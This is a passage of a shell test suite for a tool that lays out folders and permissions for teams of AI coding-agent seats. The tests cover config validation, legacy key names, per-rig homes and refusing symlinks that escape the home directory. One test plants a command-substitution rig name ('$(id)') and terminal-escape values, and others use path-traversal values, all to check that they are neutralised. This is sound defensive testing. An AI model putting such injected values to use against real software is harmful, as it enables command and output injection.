  expect_not "$1: nothing started" '^rig up' "$CALLS"
  expect "$1: nothing made" '^ok$' <([ ! -e "$WORK/home/work" ] && echo ok)
}
both_names "both shared_dirs and vm_shared_dirs" 'data["shared_dirs"] = data["vm_shared_dirs"]' \
  '^omarig-vm: rigs\.yaml: `shared_dirs:` and `vm_shared_dirs:` are the same setting; keep `vm_shared_dirs:` and delete `shared_dirs:`$'
both_names "both project_dirs and repo_dirs at the top" 'data["project_dirs"] = ["specs"]' \
  'rigs\.yaml: `project_dirs:` and `repo_dirs:` are the same setting; keep `repo_dirs:` and delete `project_dirs:`$'
both_names "both project_dirs and repo_dirs under a rig" 'data["rigs"][0]["project_dirs"] = ["a"]; data["rigs"][0]["repo_dirs"] = ["b"]' \
  'rigs\.yaml: `project_dirs:` and `repo_dirs:` are the same setting; keep `repo_dirs:` and delete `project_dirs:` \(rig example-team: under the rig\)$'
both_names "both seat_shared_dirs and seat_access" 'data["rigs"][0]["seat_shared_dirs"] = data["rigs"][0]["seat_access"]' \
  'rigs\.yaml: `seat_shared_dirs:` and `seat_access:` are the same setting; keep `seat_access:` and delete `seat_shared_dirs:` \(rig example-team: under the rig\)$'
# as_written <name> <python statement> <pattern>: an error names the key as rigs.yaml writes it.
as_written() {
  th_team
  set_manifest "$2"
  h rigs-up
  expect "$1" "$3"
  expect_not "$1: nothing started" '^rig up' "$CALLS"
}
as_written "a bad entry under shared_dirs: the message says shared_dirs" \
  'data["shared_dirs"] = [{"path": "~/work/x", "colour": "red"}]' 'rigs\.yaml: shared_dirs: entry 1 has an unknown key'
as_written "a bad entry under vm_shared_dirs: the message says vm_shared_dirs" \
  'data["vm_shared_dirs"] = [{"path": "~/work/x", "colour": "red"}]' 'rigs\.yaml: vm_shared_dirs: entry 1 has an unknown key'
as_written "project_dirs not a list: the message says project_dirs" \
  'data["project_dirs"] = data.pop("repo_dirs") and "specs"' 'rigs\.yaml: `project_dirs:` must be a list of folder names, e\.g\. project_dirs: \[specs, reviews\]'
as_written "a rig's project_dirs with a path: the message says project_dirs" \
  'data["rigs"][0]["project_dirs"] = ["a/b"]' 'rigs\.yaml: rig example-team: project_dirs: entry 1 must be a plain folder name'
as_written "seat_shared_dirs with an unknown seat: the message says seat_shared_dirs" \
  'r = data["rigs"][0]; r.pop("seat_access"); r["seat_shared_dirs"] = {"no.seat": []}' 'rigs\.yaml: rig example-team: seat_shared_dirs has a key that is no seat'
as_written "a bad seat entry under seat_shared_dirs: the message says seat_shared_dirs" \
  'r = data["rigs"][0]; r["seat_shared_dirs"] = r.pop("seat_access"); r["seat_shared_dirs"]["orch.lead"] = [{"path": "projects/example-project/specs", "colour": "red"}]' \
  'rigs\.yaml: seat_shared_dirs: rig example-team, seat orch\.lead, entry 1 has an unknown key'
as_written "seat_access with an unknown seat: the message says seat_access" \
  'data["rigs"][0]["seat_access"] = {"no.seat": []}' 'rigs\.yaml: rig example-team: seat_access has a key that is no seat'
as_written "old names, a seat path the team doesn't list: names shared_dirs and project_dirs" \
  'data["project_dirs"] = data.pop("repo_dirs"); data["shared_dirs"] = []; r = data["rigs"][0]; r["seat_shared_dirs"] = r.pop("seat_access"); r["seat_shared_dirs"]["orch.lead"] = [{"path": "projects/example-project/notes"}]' \
  'the directory is not in the team.s shared_dirs .*the folders in project_dirs;'
as_written "mixed: old names at the top, the rig's own repo_dirs: names the rig's repo_dirs" \
  'data["project_dirs"] = data.pop("repo_dirs"); r = data["rigs"][0]; r["repo_dirs"] = ["specs", "spikes", "reviews", "drafts"]; r["seat_access"]["orch.lead"] = [{"path": "projects/example-project/notes"}]' \
  'the directory is not in the team.s vm_shared_dirs .*the folders in repo_dirs;'
as_written "mixed: a rig's own project_dirs, the top level's repo_dirs: names the rig's project_dirs" \
  'r = data["rigs"][0]; r["project_dirs"] = ["specs", "spikes", "reviews", "drafts"]; r["seat_access"]["orch.lead"] = [{"path": "projects/example-project/notes"}]' \
  'the directory is not in the team.s vm_shared_dirs .*the folders in project_dirs;'
# Where the old name is not valid, the new one is not either: ignored, as before.
th_team
set_manifest 'data["seat_access"] = {"no.seat": []}; data["rigs"][0]["vm_shared_dirs"] = [{"path": "/"}]'
h rigs-up
expect "new names at a place where the old ones aren't valid: ignored, rigs up succeeds" '^exit=0$'
expect_not "new names at the wrong place: nothing about them" 'no seat|vm_shared_dirs: entry'
echo "  legacy-keys"
# lk <name> <rigs.yaml for printf %b, - for none, = to keep it> <expected lines for printf %b, or
# empty>: the query's answer.
lk() {
  if [ "$2" != = ]; then
    rm -f "$WORK/home/rigs/rigs.yaml"
    [ "$2" = - ] || printf '%b' "$2" >"$WORK/home/rigs/rigs.yaml"
  fi
  hq legacy-keys >"$HQ/lk"
  expect "legacy-keys, $1: exit 0" '^0$' "$HQ/rc"
  if [ -z "$3" ]; then expect_empty "legacy-keys, $1: no output" "$HQ/lk"
  else same_out "legacy-keys, $1: the lines" <(printf '%b\n' "$3") "$HQ/lk"; fi
}
th_team
lk "the template: only the new names" = ''
lk "no file" - ''
lk "not YAML" 'rigs: [\n  - {name: a\n' ''
lk "a list, not a mapping" '- shared_dirs: []\n' ''
lk "not UTF-8" 'shared_dirs: "\xff\xfe"\n' ''
lk "one old key" 'version: 1\nshared_dirs: []\n' 'legacy\tshared_dirs'
lk "two old keys, in the table's order" 'version: 1\nrigs:\n  - name: a\n    seat_shared_dirs: {}\nproject_dirs: [specs]\n' 'legacy\tproject_dirs\nlegacy\tseat_shared_dirs'
lk "three old keys" 'seat_shared_dirs: 1\nproject_dirs: []\nshared_dirs: []\nrigs:\n  - {name: a, seat_shared_dirs: {}}\n' 'legacy\tshared_dirs\nlegacy\tproject_dirs\nlegacy\tseat_shared_dirs'
lk "the same key at the top and under two rigs: one line" 'project_dirs: []\nrigs:\n  - {name: a, project_dirs: [x]}\n  - {name: b, project_dirs: [y]}\n' 'legacy\tproject_dirs'
lk "an old key at a place where it isn't valid: not reported" 'seat_shared_dirs: {}\nrigs:\n  - {name: a, shared_dirs: []}\n' ''
lk "a hostile rig name and values: only names from the table" \
  'rigs:\n  - name: "$(id)"\n    project_dirs: ["\\e]0;x\\a", "legacy\\tshared_dirs\\nlegacy\\tfoo"]\n    "legacy\\tfoo": 1\n' 'legacy\tproject_dirs'
expect_not "legacy-keys: nothing from the file reaches the output" 'id|foo|x' "$HQ/lk"
h legacy-keys extra
expect "legacy-keys with an argument: refused as a usage error" '^exit=64$'
th_team
echo "  explicit cwd, Codex, the old clone"
th_team
set_members "$WORK/home/rigs/rigs/example-team/rig.yaml" \
  'if seat == "orch-lead": m["cwd"] = "~/elsewhere"' \
  'if seat == "spec-req": del m["cwd"]' \
  'if seat == "dev-review": m["runtime"] = "codex"'
git init -q "$WORK/home/work/example-project"
h rigs-up
expect "a member with its own cwd keeps it" "^~/elsewhere\$" <(member orch-lead 'm["cwd"]')
expect "a member without cwd gets its seat folder" "^$RH/work/seats/example-team/spec-req\$" <(member spec-req 'm["cwd"]')
expect "a member starting outside its seat folder: named in one note (S1)" \
  'Note: example-team: orch-lead start outside their team-home folder \(their own cwd: in rigs/example-team/rig\.yaml\)\..*cwd: "@seat"'
expect "the note names no other seat" '^1$' <(grep -c 'start outside' "$OUT")
expect "a Codex seat: its read-write directory as a writable root" "^\['$P/reviews'\]\$" <(member dev-review 'm["codex_permissions"]["writable_roots"]')
expect "a clone from before team_home: one note, left as it is" 'Note: ~/work/example-project is from before team_home; rigs up uses ~/work/projects/example-project/repo from now on'
expect "a clone from before team_home: its exclude is kept up too (N2)" '^/CLAUDE\.md$' "$WORK/home/work/example-project/.git/info/exclude"
echo "  a running rig: told how to move it, nothing changed"
th_team
EXAMPLE_RUNNING=1 h rigs-up
expect "running rig: the note with the commands" 'Note: example-team runs with its old working directories\. .*rig seat set-cwd .*rig handover .*--source rebuild'
expect_not "running rig: no seat is moved, stopped or handed over" 'rig (seat set-cwd|handover|down|seat launch|seat stop)' "$CALLS"
expect "running rig: the folders are made anyway" '^700$' <(stat -c %a "$WORK/home/work/seats/example-team/dev-impl")
expect "running rig: the note names the new folder" "set-cwd orch-lead@example-team --cwd $RH/work/seats/example-team/orch-lead "
echo "  no team_home: the layout of before (AK7)"
th_team
no_layout_keys
sed -i 's|cwd: "@seat"|cwd: "~/work/example-project"|' "$WORK/home/rigs/rigs/example-team/rig.yaml"
h rigs-up
expect "no team_home: the repo in ~/work/<name>" '^ok$' <([ -d "$WORK/home/work/example-project/.git" ] && echo ok)
expect "no team_home: no projects/ or seats/" '^ok$' <([ ! -e "$WORK/home/work/projects" ] && [ ! -e "$WORK/home/work/seats" ] && echo ok)
expect "no team_home: no team files" '^ok$' <([ ! -e "$WORK/home/work/AGENTS.md" ] && [ ! -e "$WORK/home/work/CLAUDE.md" ] && echo ok)
expect "no team_home: no team rules in the staged spec" '^ok$' <([ ! -e "$RULES_STAGED" ] && ! grep -q omarig-team-rules "$SPEC_STAGED" && echo ok)
expect "no team_home: the cwds as the spec says" '^4$' <(grep -c 'cwd: ~/work/example-project' "$SPEC_STAGED")
echo "  another team_home, two rigs, colliding ids (S1, S2)"
th_team
no_layout_keys
set_manifest 'data["team_home"] = "~/team"'
h rigs-up
for seat in orch-lead spec-req dev-impl dev-review; do
  expect "team_home ~/team: $seat starts in its folder there" "^$RH/team/seats/example-team/$seat\$" <(member "$seat" 'm["cwd"]')
done
expect "team_home ~/team: nothing in ~/work/seats" '^ok$' <([ ! -e "$WORK/home/work/seats" ] && echo ok)
rm -rf "$WORK/home/team"
th_team
set_manifest 'data["rigs"].append(dict(data["rigs"][0], name="second-team"))'
h rigs-up
SPEC2="$WORK/home/.local/state/omarig/rigs/second-team/rigs/example-team/rig.yaml"
expect "two rigs, same seat ids: the first rig's folder" "^$RH/work/seats/example-team/dev-impl\$" <(member dev-impl 'm["cwd"]')
expect "two rigs, same seat ids: the second rig's own folder" "cwd: $RH/work/seats/second-team/dev-impl\$" "$SPEC2"
expect "two rigs: both folders made, owner only" '^700 700$' <(stat -c %a "$WORK/home/work/seats/example-team/dev-impl" "$WORK/home/work/seats/second-team/dev-impl" | paste -sd' ')
th_team
no_layout_keys
set_manifest 'data["team_home"] = "~/work"'
set_members "$WORK/home/rigs/rigs/example-team/rig.yaml" 'm["cwd"] = "@seat"'
python3 - "$WORK/home/rigs/rigs/example-team/rig.yaml" <<'PY'
import sys, yaml
p = sys.argv[1]
spec = yaml.safe_load(open(p))
member = dict(spec["pods"][0]["members"][0])
spec["pods"].append({"id": "a-b", "label": "A", "members": [dict(member, id="c")]})
spec["pods"].append({"id": "a", "label": "B", "members": [dict(member, id="b-c")]})
yaml.safe_dump(spec, open(p, "w"), sort_keys=False)
PY
h rigs-up
expect "two seats joining to one folder name: refused, both named (S2)" 'the seats a-b\.c and a\.b-c would share the seat folder a-b-c'
expect "joining ids: nothing made" '^ok$' <([ ! -e "$WORK/home/work" ] && echo ok)
expect_not "joining ids: nothing started" '^rig up' "$CALLS"
echo "  share paths relative to team_home (R2-1)"
th_team
set_manifest 'data["team_home"] = "~/team"'
h rigs-up
expect_not "the template under ~/team: no refusal" 'omarig-vm:'
PT="$RH/team/projects/example-project"
expect "the template under ~/team: spec-req writes specs there" "^\['Edit\(/$PT/specs/\*\*\)'\]\$" <(member spec-req '[r for r in m["claude_permissions"]["allow"] if r.startswith("Edit(")]')
expect "the template under ~/team: dev-review writes reviews there" "^\['Edit\(/$PT/reviews/\*\*\)'\]\$" <(member dev-review '[r for r in m["claude_permissions"]["allow"] if r.startswith("Edit(")]')
expect "the template under ~/team: nothing under ~/work" '^ok$' <(grep -q "$RH/work/" "$SPEC_STAGED" || echo ok)
rm -rf "$WORK/home/team"
th_team
h rigs-up
cp "$SPEC_STAGED" "$WORK/staged-relative"
th_team
sed -i 's|path: projects/example-project/|path: ~/work/projects/example-project/|' "$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "absolute share paths still work: the same staged spec as the relative ones" '^ok$' <(cmp -s "$SPEC_STAGED" "$WORK/staged-relative" && echo ok)
th_team
set_manifest 'data["vm_shared_dirs"] = [{"path": "notes", "access": "read-write"}]; [r.pop("seat_access") for r in data["rigs"]]'
h rigs-up
expect "vm_shared_dirs: a relative path is made under team_home" '^700$' <(stat -c %a "$WORK/home/work/notes" 2>&1)
expect "vm_shared_dirs: a relative path is granted there" "Edit\(/$RH/work/notes/\*\*\)" "$SPEC_STAGED"
th_team
set_manifest 'data["vm_shared_dirs"] = [{"path": "projects/example-project/specs", "access": "read"}]; [r.pop("seat_access") for r in data["rigs"]]'
h rigs-up
PW="$RH/work/projects/example-project"
expect "a repo_dirs folder listed as read: the team's entry wins, no seat writes it" '^ok$' <(python3 - "$SPEC_STAGED" "$PW" <<'PY'
import sys, yaml
spec, pw = yaml.safe_load(open(sys.argv[1])), sys.argv[2]
ms = [m for pod in spec["pods"] for m in pod["members"]]
ok = all(f"Read(/{pw}/specs/**)" in m["claude_permissions"]["allow"]
         and f"Edit(/{pw}/specs/**)" not in m["claude_permissions"]["allow"]
         and f"Edit(/{pw}/specs/**)" in m["claude_permissions"]["deny"]
         and f"Edit(/{pw}/reviews/**)" in m["claude_permissions"]["allow"] for m in ms)
print("ok" if ms and ok else "no")
PY
)
echo "  document folders derived from the layout, per rig and per project (OMARIG-100)"
# Two projects, a second rig with its own repo_dirs, one derived folder switched off by the team's own
# entry and one folder of the team's own with docs: true.
th_team
set_manifest 'data["repos"].append({"name": "second-project"}); [r.pop("seat_access") for r in data["rigs"]]; data["rigs"].append(dict(data["rigs"][0], name="second-team", repo_dirs=["drafts"])); data["vm_shared_dirs"] = [{"path": "projects/example-project/reviews", "access": "read-write"}, {"path": "notes", "access": "read-write", "docs": True}]'
h rigs-up
expect_not "derived docs: no refusal" 'omarig-vm:|Traceback'
# marked <note file>: the shown paths whose line carries the marker, sorted, on one line.
marked() {
  sed -n 's/^- ~\/work\/\([^ ]*\) (.*; the person you work for reads this folder)$/\1/p' "$1" | sort | paste -sd' '
}
NA="$(dirname "$SPEC_STAGED")/shared-dirs/dev-impl.md"
NB="$WORK/home/.local/state/omarig/rigs/second-team/rigs/example-team/shared-dirs/dev-impl.md"
expect "derived docs: every project's repo_dirs folders are marked, the switched-off one and the repos not" \
  '^notes projects/example-project/specs projects/example-project/spikes projects/second-project/reviews projects/second-project/specs projects/second-project/spikes$' <(marked "$NA")
expect "derived docs: the switched-off folder is still shared, without the marker" \
  '^- ~/work/projects/example-project/reviews \(read and write\)$' "$NA"
expect "derived docs: a repo is shared, never marked" '^- ~/work/projects/second-project/repo \(read only, do not write there\)$' "$NA"
expect "derived docs: the second rig has its own folders" '^notes projects/example-project/drafts projects/second-project/drafts$' <(marked "$NB")
expect_not "derived docs: the second rig has none of the first rig's folders" '/(specs|spikes) ' "$NB"
th_team
set_manifest 'data["rigs"][0]["seat_access"]["dev.impl"] = [{"path": "~/elsewhere/specs"}]'
h rigs-up
expect "a seat's path outside team_home: the message names team_home" 'seat dev.impl, entry 1: the directory is not in the team.s vm_shared_dirs or this rig.s rig_shared_dirs \(it lies outside team_home, ~/work\)\..*write them relative to team_home, e\.g\. path: projects/<name>/repo'
expect_not "a seat's path outside team_home: nothing started" '^rig up' "$CALLS"
th_team
set_manifest 'data["rigs"][0]["seat_access"]["dev.impl"] = [{"path": "projects/other/repo"}]'
h rigs-up
expect "a seat's path inside team_home but not listed: says inside" 'seat dev.impl, entry 1: the directory is not in the team.s vm_shared_dirs or this rig.s rig_shared_dirs \(it lies inside team_home, ~/work\)'
for bad in "../x" "projects/../x" "~x" ".hidden"; do
  th_team
  set_manifest "data['rigs'][0]['seat_access']['dev.impl'] = [{'path': '$bad'}]"
  h rigs-up
  expect "a relative path $bad: refused" 'seat dev.impl, entry 1: (write the path plainly|the path must start with|no part of the path may start with)'
  expect_not "a relative path $bad: nothing started" '^rig up' "$CALLS"
done
team ""
sed -i 's|^version: 1$|version: 1\nshared_dirs:\n  - path: notes|' "$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "a relative path without team_home: refused, names team_home" 'entry 1: the path must start with ~/ or be absolute .*relative to team_home, and rigs\.yaml has none'
echo "  @seat without team_home"
th_team
no_layout_keys
h rigs-up
expect "cwd: @seat without team_home: refused with the fix" 'rig example-team: a member has cwd: "@seat" .*but rigs.yaml has no team_home\. Add e\.g\. team_home: ~/work'
expect "@seat without team_home: nothing made" '^ok$' <([ ! -e "$WORK/home/work" ] && echo ok)
expect_not "@seat without team_home: nothing started" '^rig up' "$CALLS"
echo "  bad team_home: one message, nothing made"
# bad_home <name> <value> <pattern>
bad_home() {
  th_team
  sed -i "s|^team_home: .*|team_home: $2|" "$WORK/home/rigs/rigs.yaml"
  h rigs-up
  expect "$1" "$3"
  expect_not "$1: no traceback" 'Traceback'
  expect_not "$1: nothing started" '^rig up' "$CALLS"
  expect "$1: nothing made" '^ok$' <([ ! -e "$WORK/home/work/seats" ] && echo ok)
}
bad_home "relative team_home refused" "work" 'rigs.yaml: team_home: the path must start with ~/'
bad_home "/ refused" "/" 'rigs.yaml: team_home: write the path plainly'
bad_home "the home itself refused" "$WORK/home" 'rigs.yaml: team_home: the directory must be strictly below your home directory'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_home "a dot directory refused" "~/.work" 'rigs.yaml: team_home: no part of the path may start with'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_home ".. refused" "~/work/../x" 'rigs.yaml: team_home: write the path plainly'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_home "201 characters refused" "~/$(printf 'a%.0s' $(seq 1 200))" 'rigs.yaml: team_home: the path may use only'
bad_home "a list refused" "[a, b]" 'rigs.yaml: `team_home:` must be a path'
bad_home "an unquoted ~ refused, not read as no team home (N2)" "~" 'rigs.yaml: `team_home:` has no path'
bad_home "an empty team_home refused (N2)" "" 'rigs.yaml: `team_home:` has no path'
mkdir -p "$WORK/outside" && ln -sfn "$WORK/outside" "$WORK/home/out"
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_home "a symlink out of the home refused" "~/out" 'rigs.yaml: team_home: the directory must be strictly below your home directory'
th_team && echo x >"$WORK/home/afile" && sed -i 's|^team_home: .*|team_home: ~/afile|' "$WORK/home/rigs/rigs.yaml"
h rigs-up
expect "a file as team_home refused" 'rigs.yaml: team_home: the path exists and is not a directory'
th_team && mkdir -p "$WORK/home/work" && ln -sfn "$WORK/outside" "$WORK/home/work/seats"
h rigs-up
expect "a symlinked seats/ pointing out of the home: stops (A27)" 'team_home: ~/work/seats is not a plain directory'
expect "a symlinked seats/: nothing written outside" '^ok$' <([ -z "$(ls -A "$WORK/outside")" ] && echo ok)
expect_not "a symlinked seats/: nothing started" '^rig up' "$CALLS"
expect "a symlinked seats/: no other folder made before the stop (S3)" '^seats$' <(ls "$WORK/home/work")
th_team && mkdir -p "$WORK/home/work/projects" && ln -sfn "$WORK/outside" "$WORK/home/work/projects/example-project"
set_manifest '[r.pop("seat_access") for r in data["rigs"]]'   # those entries would refuse the link first
h rigs-up
expect "a symlinked project folder: stops (A27)" 'team_home: ~/work/projects/example-project is not a plain directory'
expect "a symlinked project folder: no seats/ made before the stop (S3)" '^projects$' <(ls "$WORK/home/work")
expect "a symlinked project folder: nothing written outside" '^ok$' <([ -z "$(ls -A "$WORK/outside")" ] && echo ok)
th_team && mkdir -p "$WORK/home/work/projects/example-project" && ln -sfn "$WORK/outside" "$WORK/home/work/projects/example-project/specs"
set_manifest '[r.pop("seat_access") for r in data["rigs"]]'   # those entries would refuse the link first
h rigs-up
expect "a symlinked repo_dirs folder: stops (A27)" 'team_home: ~/work/projects/example-project/specs is not a plain directory'
expect_not "a symlinked repo_dirs folder: nothing started" '^rig up' "$CALLS"
expect "a symlinked repo_dirs folder: nothing written outside" '^ok$' <([ -z "$(ls -A "$WORK/outside")" ] && echo ok)
th_team && sed -i '0,/- id: lead/s//- id: "le\/ad"/' "$WORK/home/rigs/rigs/example-team/rig.yaml"
python3 - "$WORK/home/rigs/rigs.yaml" <<'PY'
import sys, yaml
data = yaml.safe_load(open(sys.argv[1]))
for rig in data["rigs"]:
    rig.pop("seat_access", None)
yaml.safe_dump(data, open(sys.argv[1], "w"), sort_keys=False)
PY
h rigs-up
expect "a seat id with / refused before any folder (A27)" 'rig spec: a pod or member id may use only letters'
expect "a seat id with /: no seat folder" '^ok$' <([ ! -e "$WORK/home/work/seats" ] && echo ok)
rm -rf "$WORK/home/work" "$WORK/home/rigs" "$WORK/home/out" "$WORK/home/afile"

echo "team home per rig (OMARIG-49, A27)"
cp "$WORK/bin/rig" "$WORK/rig.keep49"
# m49 <python>: the template as the team repo with a second spec, rigs/old-team (old cwds), and rigs.yaml
# built from `data` in Python; R(name, spec, **keys) makes a rig entry. Nothing made yet.
m49() {
  th_team
  rm -rf "$WORK/home/team-a" "$WORK/home/team-b" "$WORK/home/team-c" "$WORK/home/team-new" "$WORK/home/teams" "$WORK/home/work"
  cp -R "$WORK/home/rigs/rigs/example-team" "$WORK/home/rigs/rigs/old-team"
  sed -i 's|cwd: "@seat"|cwd: "~/work/old-project"|' "$WORK/home/rigs/rigs/old-team/rig.yaml"
  python3 - "$WORK/home/rigs/rigs.yaml" "$1" <<'PY'
import sys, yaml
data = {"version": 1}
def R(name, spec="rigs/example-team/rig.yaml", **keys):
    return dict(name=name, spec=spec, **keys)
exec(sys.argv[2], {"data": data, "R": R})
yaml.safe_dump(data, open(sys.argv[1], "w"), sort_keys=False)
PY
}
ST="$WORK/home/.local/state/omarig/rigs"
OLD='data["repos"] = [{"name": "old-project"}]; data["rigs"] = [R("old-team", "rigs/old-team/rig.yaml")'
NEW='R("new-team", team_home="~/team-new", repo_dirs=["specs"], repos=[{"name": "new-project"}])'
echo "  side by side (AC 2)"
m49 "$OLD, $NEW]"
h rigs-up
expect "side by side: exit 0" '^exit=0$'
expect "side by side: the old rig's repo in ~/work" '^ok$' <([ -d "$WORK/home/work/old-project/.git" ] && echo ok)
expect "side by side: the new rig's repo, its folder and seats under its home" '^ok$' <([ -d "$WORK/home/team-new/projects/new-project/repo/.git" ] && [ -d "$WORK/home/team-new/projects/new-project/specs" ] && [ -d "$WORK/home/team-new/seats/new-team/dev-impl" ] && echo ok)
expect "side by side: no repo in the other's place" '^ok$' <([ ! -e "$WORK/home/work/new-project" ] && [ ! -e "$WORK/home/team-new/projects/old-project" ] && [ ! -e "$WORK/home/work/projects" ] && echo ok)
expect "side by side: the new rig's seats in their folders" "cwd: $RH/team-new/seats/new-team/dev-impl\$" "$ST/new-team/rigs/example-team/rig.yaml"
expect "side by side: the new rig gets its specs folder" "Edit\(/$RH/team-new/projects/new-project/specs/\*\*\)" "$ST/new-team/rigs/example-team/rig.yaml"
expect "side by side: the new rig gets the team rules" 'omarig-team-rules' "$ST/new-team/rigs/example-team/rig.yaml"
expect_not "side by side: nothing of the new rig in the old rig's spec" 'team-new|omarig-team-rules|claude_permissions' "$ST/old-team/rigs/old-team/rig.yaml"
cp "$ST/old-team/rigs/old-team/rig.yaml" "$WORK/old-spec49"; grep ' old-team' "$CALLS" >"$WORK/old-calls49"
m49 "$OLD]"
h rigs-up
same_out "side by side: the old rig's staged spec as without the new rig" "$WORK/old-spec49" "$ST/old-team/rigs/old-team/rig.yaml"
grep ' old-team' "$CALLS" >"$WORK/old-calls49b"
same_out "side by side: the old rig's rig calls as without the new rig" "$WORK/old-calls49" "$WORK/old-calls49b"
echo "  no shares across rigs (AC 3)"
TWO='data["rigs"] = [R("a-team", team_home="~/team-a", repo_dirs=["specs"], repos=[{"name": "pa"}]), R("b-team", team_home="~/team-b", repo_dirs=["specs"], repos=[{"name": "pb"}])'
m49 "$TWO]"
h rigs-up
expect "two homes: exit 0" '^exit=0$'
expect "two homes: a-team gets its own project" "/$RH/team-a/projects/pa/specs" "$ST/a-team/rigs/example-team/rig.yaml"
expect_not "two homes: nothing of b-team in a-team's spec or notes" 'team-b|/pb' <(cat "$ST/a-team/rigs/example-team/rig.yaml" "$ST/a-team/rigs/example-team/shared-dirs/"*)
expect_not "two homes: nothing of a-team in b-team's spec or notes" 'team-a|/pa' <(cat "$ST/b-team/rigs/example-team/rig.yaml" "$ST/b-team/rigs/example-team/shared-dirs/"*)
# Both rigs exist now: a second run checks each rig's list against its launched spec and records it
# (apply_existing); unchanged lists make no call.
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"a-team\",\"status\":\"stopped\"},{\"name\":\"b-team\",\"status\":\"stopped\"}]'
exit 0"
rm -rf "$WORK/home/.local/state/omarig/shared-dirs"
h rigs-up
expect_not "existing rigs: no permission call, the lists are the launched ones" '^rig seat set-permissions' "$CALLS"
expect "existing rigs: a-team's recorded list holds its own project" "/$RH/team-a/projects/pa/specs" "$WORK/home/.local/state/omarig/shared-dirs/a-team.json"
expect "existing rigs: b-team's recorded list holds its own project" "/$RH/team-b/projects/pb/specs" "$WORK/home/.local/state/omarig/shared-dirs/b-team.json"
expect_not "existing rigs: a-team's recorded list has nothing of b-team" 'team-b|/pb' "$WORK/home/.local/state/omarig/shared-dirs/a-team.json"
expect_not "existing rigs: b-team's recorded list has nothing of a-team" 'team-a|/pa' "$WORK/home/.local/state/omarig/shared-dirs/b-team.json"
# The same two rigs running: rigs up skips them and still checks each one's list (apply_existing,
# the running path); each rig gets only its own (A26, A27).
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1 \$2\" = 'ps --json' ] && echo '[{\"name\":\"kernel\",\"status\":\"running\"},{\"name\":\"a-team\",\"status\":\"running\"},{\"name\":\"b-team\",\"status\":\"running\"}]'
exit 0"
rm -rf "$WORK/home/.local/state/omarig/shared-dirs"
h rigs-up
expect "two running rigs: both skipped" '==> b-team: already running, skipped'
expect_not "two running rigs: no permission call, the lists are the launched ones" '^rig seat set-permissions' "$CALLS"
expect "two running rigs: a-team's recorded list holds its own project" "/$RH/team-a/projects/pa/specs" "$WORK/home/.local/state/omarig/shared-dirs/a-team.json"
expect "two running rigs: b-team's recorded list holds its own project" "/$RH/team-b/projects/pb/specs" "$WORK/home/.local/state/omarig/shared-dirs/b-team.json"
expect_not "two running rigs: a-team's recorded list has nothing of b-team" 'team-b|/pb' "$WORK/home/.local/state/omarig/shared-dirs/a-team.json"
expect_not "two running rigs: b-team's recorded list has nothing of a-team" 'team-a|/pa' "$WORK/home/.local/state/omarig/shared-dirs/b-team.json"
cp "$WORK/rig.keep49" "$WORK/bin/rig"
m49 "$TWO]; data[\"rigs\"][0][\"seat_access\"] = {\"dev.impl\": [{\"path\": \"~/team-b/projects/pb/specs\"}]}"
h rigs-up
expect "seat_access into another rig's layout: refused as unlisted" "rig a-team, seat dev\.impl, entry 1: the directory is not in the team's vm_shared_dirs"
expect_not "seat_access into another rig's layout: nothing started" '^rig up' "$CALLS"
echo "  one repo in two rigs (AC 4)"
m49 'data["rigs"] = [R("a-team", team_home="~/team-a", repos=[{"name": "both"}]), R("b-team", team_home="~/team-b", repos=[{"name": "both"}])]'
h rigs-up
expect "two homes: two clones" '^ok$' <([ -d "$WORK/home/team-a/projects/both/repo/.git" ] && [ -d "$WORK/home/team-b/projects/both/repo/.git" ] && echo ok)
expect "two homes: a-team gets its clone" "Read\(/$RH/team-a/projects/both/repo/\*\*\)" "$ST/a-team/rigs/example-team/rig.yaml"
expect_not "two homes: not b-team's" 'team-b' "$ST/a-team/rigs/example-team/rig.yaml"
m49 'data["rigs"] = [R("a-team", team_home="~/team-c", repos=[{"name": "both"}]), R("b-team", team_home="~/team-c", repos=[{"name": "both"}])]'
h rigs-up
expect "one home: one clone" '^1$' <(grep -c 'creating an empty local repo' "$OUT")
for r in a-team b-team; do
  expect "one home: $r gets it" "Read\(/$RH/team-c/projects/both/repo/\*\*\)" "$ST/$r/rigs/example-team/rig.yaml"
done
m49 'data["rigs"] = [R("a-team", "rigs/old-team/rig.yaml", repos=[{"name": "both"}]), R("b-team", "rigs/old-team/rig.yaml", repos=[{"name": "both"}])]'
h rigs-up
expect "no home: one clone in ~/work" '^1 ok$' <(grep -c 'creating an empty local repo' "$OUT" | tr '\n' ' '; [ -d "$WORK/home/work/both/.git" ] && echo ok)
expect_not "no home: no derived share" 'claude_permissions|work/both/' "$ST/a-team/rigs/old-team/rig.yaml"
echo "  per key: the rig's own value, else the top-level one"
m49 'data.update(team_home="~/work", repo_dirs=["specs"], repos=[{"name": "top-p"}]); data["rigs"] = [R("a-team", repos=[{"name": "own-p"}]), R("b-team")]'
h rigs-up
expect "own repos, top-level home and repo_dirs" '^ok$' <([ -d "$WORK/home/work/projects/own-p/repo/.git" ] && [ -d "$WORK/home/work/projects/own-p/specs" ] && echo ok)
expect "no own keys: the top-level repos" '^ok$' <([ -d "$WORK/home/work/projects/top-p/repo/.git" ] && echo ok)
expect_not "a-team gets only its own repo" 'top-p' "$ST/a-team/rigs/example-team/rig.yaml"
expect_not "b-team only the top-level one" 'own-p' "$ST/b-team/rigs/example-team/rig.yaml"
m49 'data.update(team_home="~/work", repos=[{"name": "top-p"}]); data["rigs"] = [R("a-team", repos=[{"name": "own-p"}])]'
h rigs-up
expect "a top-level repo no rig uses: not cloned" '^ok$' <([ ! -e "$WORK/home/work/projects/top-p" ] && echo ok)
m49 'data.update(repos=[{"name": "top-p"}], repo_dirs=["specs"]); data["rigs"] = [R("a-team", team_home="~/team-a")]'
h rigs-up
expect "top-level repo_dirs with a rig's home: used there" '^ok$' <([ -d "$WORK/home/team-a/projects/top-p/specs" ] && echo ok)
